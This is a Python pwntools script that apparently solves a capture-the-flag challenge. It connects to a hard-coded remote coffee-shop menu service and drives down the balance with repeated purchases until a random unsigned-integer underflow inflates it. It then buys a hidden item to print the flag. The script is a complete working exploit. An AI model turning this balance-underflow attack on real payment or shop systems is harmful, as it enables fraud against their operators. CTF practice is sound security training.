# solver.py
from pwn import *
import re, time

HOST, PORT = "20.42.80.181", 1338

context.log_level = "info"    # set to 'debug' to see raw I/O
context.timeout   = 20

PROMPT_RE = br"Please enter your choice:\s*"
BAL_RE    = re.compile(r"You have \$\s*([0-9]+)")

def connect():
    p = remote(HOST, PORT)
    # Drain initial banner/menu once
    _ = p.clean(timeout=3)
    return p

def step_choice(p, n, pause=0.03):
    """Wait for prompt -> send choice -> read until next prompt.
       Return (text_between_prompts, parsed_balance or None)."""
    p.recvregex(PROMPT_RE, timeout=10)
    p.sendline(str(n).encode())

    # Let the server print; then capture everything up to the next prompt
    chunk = p.recvregex(PROMPT_RE, timeout=10)
    # small pause to avoid overwhelming the service
    time.sleep(pause)

    text = chunk.decode("latin-1", "ignore")
    m = BAL_RE.search(text)
    bal = int(m.group(1)) if m else None
    return text, bal

def run():
    while True:  # auto-retry from scratch if the service drops us
        try:
            p = connect()
            log.info("Connected.")

            # Phase 1: reduce balance until < 4 using Mocha (4)
            # (we don’t assume starting balance; we measure it)
            for i in range(300):  # safety upper bound
                _, bal = step_choice(p, 4)
                if bal is not None:
                    log.info(f"[mocha {i+1}] balance={bal}")
                    if bal < 4:
                        break
            else:
                log.failure("Could not reduce balance below 4 with Mochas")
                p.close()
                return

            # Phase 2: trigger unsigned underflow via Cappuccino (3)
            for t in range(1, 200):  # RNG hit usually <10; 200 is generous
                _, bal = step_choice(p, 3)
                log.info(f"[cap {t}] balance={bal}")
                if bal is not None and bal >= 2047483647:
                    log.success(f"Underflow triggered! balance={bal}")
                    break
            else:
                log.failure("Did not trigger RNG underflow; retrying whole run...")
                p.close()
                continue  # reconnect and try again

            # Phase 3: buy Surprise (5) and print flag
            text, _ = step_choice(p, 5)
            # after buying 5, program likely prints flag and exits (no more prompt)
            # capture remaining output
            rest = p.recvall(timeout=3).decode("latin-1", "ignore")
            print((text + rest))
            p.close()
            return

        except EOFError:
            log.warning("Remote closed connection; retrying from scratch...")
            try:
                p.close()
            except Exception:
                pass
            time.sleep(1)
        except KeyboardInterrupt:
            raise
        except Exception as e:
            log.exception(f"Unexpected error: {e}")
            try:
                p.close()
            except Exception:
                pass
            time.sleep(1)

if __name__ == "__main__":
    run()
